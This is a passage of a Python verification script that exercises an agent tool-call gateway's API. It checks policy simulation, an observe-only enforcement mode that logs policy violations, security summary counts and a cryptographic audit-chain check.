            f"/api/v1/projects/{project_id}/policies/{m_policy_id}/simulate",
            json={
                "tool_name": "read_file",
                "is_side_effect": False,
                "arguments": {"path": "/workspace/notes.txt"},
                "session_tainted": False,
                "has_untrusted_argument": False,
            },
            headers=headers,
        )
        assert sim_resp.status_code == 200
        sim_data = sim_resp.json()
        assert sim_data["action"] == "deny"
        assert sim_data["reason_code"] == "POLICY_ERROR"
        assert sim_data["is_error"] is True
        self.log_pass("Simulate dry-run endpoint matched live runtime failure exactly")

    async def verify_scenario_e(self, token: str, project_id: str, policy_id: str):
        print("\n[*] 9. Verifying Scenario E (Observe Enforcement Mode)...")
        headers = {"Authorization": f"Bearer {token}"}

        # Create session with enforcement_mode="observe"
        sess_resp = await self.client.post(
            f"/api/v1/projects/{project_id}/gateway/sessions",
            json={
                "policy_id": policy_id,
                "enforcement_mode": "observe",
                "approval_mode": "human",
                "limits": {"max_calls": 50, "calls_per_minute": 60, "max_arg_bytes": 65536},
                "seed": 202,
                "ttl_seconds": 3600,
            },
            headers=headers,
        )
        assert sess_resp.status_code == 201
        sess_data = sess_resp.json()
        session_id = sess_data["id"]
        gw_token = sess_data["session_token"]
        gw_headers = {"Authorization": f"Bearer {gw_token}"}

        # Call write_file (which in strict mode requires approval or blocks).
        # In observe mode, it should execute and succeed, but log OBSERVED_POLICY_VIOLATION.
        exec_resp = await self.client.post(
            "/api/v1/gateway/execute",
            json={
                "tool_name": "write_file",
                "arguments": {"path": "/workspace/observed.txt", "content": "observed content"},
            },
            headers=gw_headers,
        )
        assert exec_resp.status_code == 200
        exec_data = exec_resp.json()
        assert exec_data["status"] == "success"
        self.log_pass("Observe mode did not block tool call requiring approval")

        events_resp = await self.client.get(
            f"/api/v1/projects/{project_id}/gateway/sessions/{session_id}/security-events",
            headers=headers,
        )
        assert events_resp.status_code == 200
        events = events_resp.json()
        obs_events = [e for e in events if e["event_type"] == "OBSERVED_POLICY_VIOLATION"]
        assert len(obs_events) >= 1
        assert obs_events[0]["severity"] == "warning"
        self.log_pass("Observe mode recorded OBSERVED_POLICY_VIOLATION security event")

    async def verify_security_summary_and_audit(self, token: str, project_id: str):
        print("\n[*] 10. Verifying Security Summary & Cryptographic Audit Trail...")
        headers = {"Authorization": f"Bearer {token}"}

        # 10a. Security Summary
        sum_resp = await self.client.get(
            f"/api/v1/projects/{project_id}/security/summary",
            headers=headers,
        )
        assert sum_resp.status_code == 200, f"Summary failed: {sum_resp.text}"
        summary = sum_resp.json()
        assert summary["total_tool_calls"] > 0
        assert summary["denied_calls"] > 0
        assert summary["security_events_count"] > 0
        assert summary["tainted_sessions_count"] > 0
        self.log_pass(
            f"Security summary reflects active metrics: "
            f"{summary['total_tool_calls']} calls, {summary['denied_calls']} denied, "
            f"{summary['security_events_count']} security events, {summary['tainted_sessions_count']} tainted sessions"
        )

        # 10b. Cryptographic Audit Chain Verification
        audit_resp = await self.client.get(
            "/api/v1/audit/verify",
            headers=headers,
        )
        assert audit_resp.status_code == 200, f"Audit verification failed: {audit_resp.text}"
        audit_data = audit_resp.json()
        assert audit_data["verified"] is True, f"Audit chain broken: {audit_data}"
        assert audit_data["total_events"] > 0
        self.log_pass(
            f"Audit chain cryptographic verification: 100% VALID across all {audit_data['total_events']} sequential events"
        )


if __name__ == "__main__":
    asyncio.run(Phase4Verifier().run())
